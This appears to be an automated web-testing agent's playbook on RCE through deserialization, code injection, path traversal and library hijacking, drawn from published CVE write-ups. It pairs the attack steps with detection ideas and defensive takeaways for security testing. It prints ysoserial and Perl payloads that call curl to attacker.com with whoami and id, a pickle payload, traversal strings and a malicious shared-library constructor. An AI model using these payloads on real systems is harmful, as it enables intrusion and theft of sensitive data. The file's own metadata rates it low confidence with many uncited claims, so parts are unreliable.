---
agent: webapp
version: 4
updated: '2026-12-15'
last_confirmed: '2026-12-15'
sources: 3
claims: 139
single_source_claims: 73
uncited_claims: 66
confidence: low
from_proposal: 20261211-085325.json
---

# Deserialization and Code Injection RCE Patterns

Legacy enterprise applications, especially healthcare and medical software, frequently contain multiple remote code execution vectors through unsafe deserialization and dynamic code evaluation. These systems often run with elevated privileges (root/SYSTEM) and accept external input without sufficient validation. Modern web applications using Flask, Django, and similar frameworks can also expose pickle deserialization when session secrets are compromised or embedded in user-controlled data. Document conversion and editing services may enable code execution through path traversal to writable directories combined with dynamic library loading, or through native scripting APIs accessible via token scope confusion.

## When this applies

- Healthcare software and medical record systems
- Enterprise applications using Java, Perl, Python, or Ruby
- Admin interfaces using serialized objects for API communication
- Document generation and templating systems
- Integration endpoints processing HL7, FHIR, or other healthcare protocols
- Legacy software with updater or management services
- Flask/Django applications with signed session cookies
- OAuth flows storing serialized objects in session state
- Document conversion and editing services (OnlyOffice, LibreOffice Online, Collabora) [567c1d5e6b7ce318-webapp]
- Services with native scripting APIs (DocBuilder, macros, plugins) [567c1d5e6b7ce318-webapp]

## Triage signals

- Admin APIs accepting binary data or serialized object formats
- Perl-based web applications (common in older healthcare systems)
- Processes running as root/SYSTEM while accepting external input
- HL7 or healthcare integration services listening on network
- Query parameters specifying module names, handlers, or code paths
- Expression evaluation in template engines, report generators, document processors
- Flask session cookies with unusually large payloads (>500 bytes)
- Session cookies containing base64-encoded pickle data
- OAuth flows with serialized flow objects in session
- Document conversion endpoints accepting format, path, or destination parameters [567c1d5e6b7ce318-webapp]
- JWT or authorization tokens intended for one purpose (viewing) accepted by privileged endpoints (scripting, conversion) [567c1d5e6b7ce318-webapp]

## Investigation path

### Test for Java deserialization

1. Intercept admin API traffic and check Content-Type headers for Java serialization indicators [24173a7618a313d7]
2. Look for binary streams, `application/x-java-serialized-object`, or base64-encoded Java objects
3. Test with ysoserial payloads for common gadget chains:
   ```bash
   java -jar ysoserial.jar CommonsCollections6 'curl http://attacker.com/$(whoami)' | base64
   ```
4. CGM CLININET used Java serialization for admin API, enabling RCE as root from local network [24173a7618a313d7]

### Test Perl expression injection

1. Locate expression evaluation features: report generators, template engines, document processors [24173a7618a313d7]
2. Input Perl code in expression fields:
   ```perl
   `curl http://attacker.com/$(id)`
   system('id')
   exec('cat /etc/passwd')
   ```
3. ConvExpr function in CGM CLININET processed Perl expressions in RTF documents without sandboxing [24173a7618a313d7]
4. Check process privileges; these often run as root in medical software

### Test dynamic module import

1. Enumerate query parameters that might specify code modules: `module`, `handler`, `action`, `class`, `plugin` [24173a7618a313d7]
2. Test directory traversal and arbitrary module injection:
   ```
   ?module=../../../../tmp/malicious
   ?handler=MIME::Base64
   ```
3. RunCGI.pm in CGM CLININET dynamically imported modules from query params and executed code [24173a7618a313d7]
4. Attempt to upload malicious module to temp directory, then reference via parameter

### Test HL7 and healthcare integration endpoints

1. Identify HL7, FHIR, or other healthcare protocol listeners (commonly port 2575 for HL7) [24173a7618a313d7]
2. Check process privileges with `ps aux | grep hl7` or equivalent
3. HL7 processes often run as root while processing untrusted external data [24173a7618a313d7]
4. Send crafted HL7 messages testing for:
   - Deserialization of object fields
   - Expression evaluation in calculated fields
   - Command injection in file paths or system calls

### Test unauthenticated admin endpoints

1. Enumerate admin/management endpoints without authentication [24173a7618a313d7]
2. Common paths in healthcare software: `/DocManagment`, `/admin`, `/api/admin`, `/management`
3. CGM CLININET exposed /DocManagment endpoint without auth, allowing patient document access [24173a7618a313d7]
4. Test deserialization on unauthenticated endpoints for highest severity

### Test updater and management services

1. Scan for network services without authentication: updaters, monitoring agents, management interfaces [24173a7618a313d7]
2. `nmap -sV -p- target` to enumerate all listening services
3. cgm-updater in CGM CLININET listened on network without authentication [24173a7618a313d7]
4. Test for command injection, file upload, or configuration modification

### Check for IP-based authentication

1. Identify services using IP-based access control: rsync, NFS, internal APIs [24173a7618a313d7]
2. Test from different network positions allowed by scope
3. Attempt IP spoofing for adjacent network services (within allowed testing boundaries)
4. CGM CLININET's rsyncd authenticated solely via source IP [24173a7618a313d7]

### Test Flask session cookie forgery with embedded secrets

1. On OAuth flows, capture Flask session cookies immediately after the authorize redirect [1cd7e5411ffa4f04]
2. Check cookie size—unusually large cookies (>500 bytes) may contain serialized objects beyond just CSRF tokens [1cd7e5411ffa4f04]
3. Decode Flask session format (payload.timestamp.signature), base64-decode and zlib-decompress the payload [1cd7e5411ffa4f04]
4. Inspect for serialized objects tagged with `' b'` or similar pickle indicators [1cd7e5411ffa4f04]
5. If session contains secrets (OAuth client_secret, API keys), test if they're reused as signing keys:
   ```python
   # For Flask/itsdangerous:
   from itsdangerous import URLSafeTimedSerializer
   secret = [redacted: credential-like value, kept in the IOC store]  # from session payload
   s = URLSafeTimedSerializer(secret, salt='cookie-session')
   # Verify signature matches
   ```
6. If signature validates with embedded secret, forge new sessions with pickle payloads [1cd7e5411ffa4f04]
7. Test with timing side-channel using `__reduce__` and `time.sleep(N)` to prove RCE:
   ```python
   import pickle
   import base64
   payload = pickle.dumps((__import__('time').sleep, (5,)), protocol=0)
   # Embed in forged session
   ```
8. Measure response times with different sleep values (0, 3, 5, 8 seconds) to confirm execution [1cd7e5411ffa4f04]
9. Test forged sessions across sibling domains sharing the same OAuth client or infrastructure [1cd7e5411ffa4f04]

### Test path traversal in document conversion

1. Locate document conversion or format transformation endpoints accepting format, output path, or destination parameters [567c1d5e6b7ce318-webapp]
2. Test path traversal in format or save-path parameters:
   ```json
   {"format": "../../../target/directory/file.ext", "savetype": 3}
   ```
3. Check if path normalization happens before or after path traversal sequences are processed [567c1d5e6b7ce318-webapp]
4. OnlyOffice complete save (savetype=3) with traversal in format field bypassed basename() sanitization, writing to ../../../../../../server/FileConverter/bin/libpthread.so.0 [567c1d5e6b7ce318-webapp]
5. Verify whether final path validation confirms result stays within intended directory boundary [567c1d5e6b7ce318-webapp]

### Test dynamic library hijacking via writable directories

1. If path traversal allows writing to application or converter directories, identify binaries with RPATH or RUNPATH containing $ORIGIN [567c1d5e6b7ce318-webapp]
2. Check ELF DT_RPATH with `readelf -d /path/to/binary | grep RPATH` or `objdump -p`
3. Binaries with $ORIGIN search their own directory before system library paths [567c1d5e6b7ce318-webapp]
4. Craft malicious shared library (libpthread.so.0, libdl.so.2, libc.so.6) with constructor executing payload:
   ```c
   __attribute__((constructor)) void init() { system("payload"); }
   ```
5. Use path traversal to write malicious .so to binary's directory
6. Trigger conversion or processing that loads the binary, causing it to load planted library [567c1d5e6b7ce318-webapp]
7. OnlyOffice x2t converter loaded planted libpthread.so.0 from its own directory during DOCX conversion [567c1d5e6b7ce318-webapp]

### Test JWT scope confusion for privileged APIs

1. Obtain JWT or authorization token intended for one purpose (document viewing, editing) [567c1d5e6b7ce318-webapp]
2. Submit same token to privileged endpoints (scripting APIs, conversion endpoints, admin functions)
3. Check if token validation only verifies signature and basic claims, not intended scope or audience [567c1d5e6b7ce318-webapp]
4. Test native scripting APIs if accessible:
   ```javascript
   // DocBuilder example
   var oZipFile = Api.CreateNativeZip();
   oZipFile.open("/target/directory", "w");
   oZipFile.write("malicious content");
   ```
5. OnlyOffice editor JWT was accepted by DocBuilder endpoint because both shared signing secret, enabling arbitrary file I/O via native API [567c1d5e6b7ce318-webapp]
6. Document which token types grant access to which endpoints and APIs

## Common vulnerable patterns

- **Java deserialization**: Admin APIs using serialized objects (CVE-2025-30047) [24173a7618a313d7]
- **Perl eval**: Expression fields calling eval, system, exec (CVE-2025-30045) [24173a7618a313d7]
- **Dynamic imports**: Module names from user input (CVE-2025-30050) [24173a7618a313d7]
- **Privileged external input**: HL7/integration services running as root (CVE-2025-30046) [24173a7618a313d7]
- **Unauthenticated services**: Updaters, management without auth (CVE-2025-30053) [24173a7618a313d7]
- **Flask session secret leakage**: OAuth secrets embedded in signed session cookies [1cd7e5411ffa4f04]
- **Pickle in sessions**: Serialized Python objects in Flask/Django session stores [1cd7e5411ffa4f04]
- **Path traversal after normalization**: Traversal sequences processed before final path validation [567c1d5e6b7ce318-webapp]
- **Dynamic library search with $ORIGIN**: Binaries loading libraries from their own directory before system paths [567c1d5e6b7ce318-webapp]
- **Token scope confusion**: Authorization tokens intended for limited operations accepted by privileged endpoints [567c1d5e6b7ce318-webapp]

## Proof of impact

- **Remote code execution**: Show command execution on target system
- **Privilege level**: Document effective user (root/SYSTEM vs web server user)
- **Network position**: Clarify if exploit requires adjacent network or works remotely
- **Data access**: Demonstrate access to sensitive data (patient records, credentials)
- **Persistence**: Show ability to modify system files or create backdoors
- **Timing proof**: Use `time.sleep(N)` with varying N and document response times to prove RCE without destructive commands [1cd7e5411ffa4f04]
- **Library hijacking**: Show planted library loaded by converter or service process [567c1d5e6b7ce318-webapp]
- **File I/O via scripting**: Demonstrate reading, writing, or deleting arbitrary files via native API access [567c1d5e6b7ce318-webapp]

## Detection ideas

- Monitor for Java serialization content types from untrusted sources
- Alert on eval, system, exec calls with user-controlled input in Perl/Python/Ruby apps
- Flag dynamic module imports where module name contains user input
- Monitor processes running as root that accept network input or process external messages
- Log all access to unauthenticated admin endpoints
- Detect updater services accepting commands without authentication
- Alert on Flask session cookies with pickle-tagged values (`' b'`) in JSON payload [1cd7e5411ffa4f04]
- Monitor for OAuth flows where session size exceeds expected bounds for state tokens [1cd7e5411ffa4f04]
- Detect session signature recomputation attempts (failed signatures followed by valid ones) [1cd7e5411ffa4f04]
- Flag document conversion requests with path traversal sequences in format, path, or save parameters [567c1d5e6b7ce318-webapp]
- Monitor for file writes outside conversion cache or temp directories [567c1d5e6b7ce318-webapp]
- Alert on JWT usage across different endpoint types (editor token to DocBuilder, viewer token to admin API) [567c1d5e6b7ce318-webapp]
- Detect shared library writes to application binary directories [567c1d5e6b7ce318-webapp]

## Pitfalls

- Testing RCE may trigger security alerts or IDS; coordinate with program
- Avoid destructive commands; use read-only proofs like `id`, `whoami`, `curl`, or `time.sleep` [1cd7e5411ffa4f04]
- Healthcare data is highly sensitive; don't access more patient data than minimum needed to prove vulnerability
- Some RCE vectors require local network position; clarify scope and network access with program
- Privilege escalation from web user to root may be separate finding; report chain clearly
- Updater services may have limited windows of vulnerability during update checks
- Timing side-channels require multiple measurements with controls to rule out network jitter [1cd7e5411ffa4f04]
- Not all embedded secrets in sessions are signing keys; cryptographically verify signature derivation [1cd7e5411ffa4f04]
- Path-traversal checks must happen after path normalization—verify the final resolved path, not intermediate strings [567c1d5e6b7ce318-webapp]
- Library hijacking requires both writable directory and triggering condition (conversion, service restart)—document full exploit chain [567c1d5e6b7ce318-webapp]
- Token scope issues may be dismissed as low severity if intended endpoint is also accessible—emphasize unintended API surface and native scripting capabilities [567c1d5e6b7ce318-webapp]

## Related techniques

- Template injection in Jinja2, Freemarker, Velocity
- XXE in XML parsers
- SQL injection leading to command execution
- Path traversal to write executable files
- Flask session tampering and secret brute-forcing
- JWT algorithm confusion and key confusion attacks
- Dynamic linker hijacking and LD_PRELOAD attacks

## Real-world cases

- CGM CLININET: Multiple RCE vectors including Java deserialization in admin API (CVE-2025-30047), Perl eval in document processing (CVE-2025-30045), dynamic module imports (CVE-2025-30050), HL7 service running as root (CVE-2025-30046), unauthenticated updater (CVE-2025-30053) [24173a7618a313d7]
- Google DevSite (developers.google.com, firebase.google.com, developer.android.com): Flask session contained pickled OAuth2WebServerFlow object with client_secret that was reused as Flask SECRET_KEY, enabling session forgery and pickle RCE on OAuth callback endpoint via timing side-channel; $90,000 bounty [1cd7e5411ffa4f04]
- Zimbra OnlyOffice Path Traversal RCE (CVE-2026-120501): Complete save (savetype=3) with traversal in format field bypassed basename() sanitization, writing malicious libpthread.so.0 to ../../../../../../server/FileConverter/bin/. x2t converter's DT_RPATH=$ORIGIN loaded planted library during DOCX conversion, executing code as zimbra user. Chain from guest JWT to OS command execution. [567c1d5e6b7ce318-webapp]
- Zimbra OnlyOffice DocBuilder Token Confusion (CVE-2026-120502): Editor JWT intended for document viewing was accepted by /docbuilder endpoint because both token types shared signing secret. DocBuilder's CreateNativeZip() API allowed JavaScript programs to read, write, and delete files as zimbra, then SaveFile() triggered x2t loading planted library. [567c1d5e6b7ce318-webapp]

## Takeaways

- Path-traversal checks must happen after path normalization (after path.join or equivalent)—verify the final resolved path still lies within the intended directory boundary [567c1d5e6b7ce318-webapp]
- ELF binaries using $ORIGIN in DT_RPATH search their own directory before system library paths—if that directory is writable by the application user, it's a code-execution primitive via planted .so files [567c1d5e6b7ce318-webapp]
- On document editor integrations, verify that signed tokens bind not just the resource but also the permitted operation—editor JWTs should not authorize file writes, internal fetches, or scripting APIs [567c1d5e6b7ce318-webapp]
- For services that accept both user-issued and guest/anonymous tokens, confirm they use separate signing secrets and that handlers validate token audience/type, not just signature validity [567c1d5e6b7ce318-webapp]
- On conversion or document-processing services, audit native APIs accessible to user-supplied scripts for file I/O primitives (read, write, delete) and check whether they enforce containment [567c1d5e6b7ce318-webapp]
- After vendor ownership or permission 'fixes', verify they survive common administrative operations like permission-repair scripts and upgrades—brittle filesystem protections may be undone by routine maintenance [567c1d5e6b7ce318-webapp]
- When a vulnerability requires 'ordinary user' access, check whether stored XSS in the same application can obtain the necessary token or session—XSS-to-backend chains often bypass the need for legitimate credentials [567c1d5e6b7ce318-webapp]

## Sources

- 24173a7618a313d7: https://cert.pl/en/posts/2026/10/CVE-2025-30043/
- 1cd7e5411ffa4f04: https://simonkoeck.com/writeups/google-devsite-flask-session-pickle-rce
- [567c1d5e6b7ce318-webapp](https://www.rapid7.com/blog/post/ve-zimbra-document-service-ssrf-and-rce-part-3)
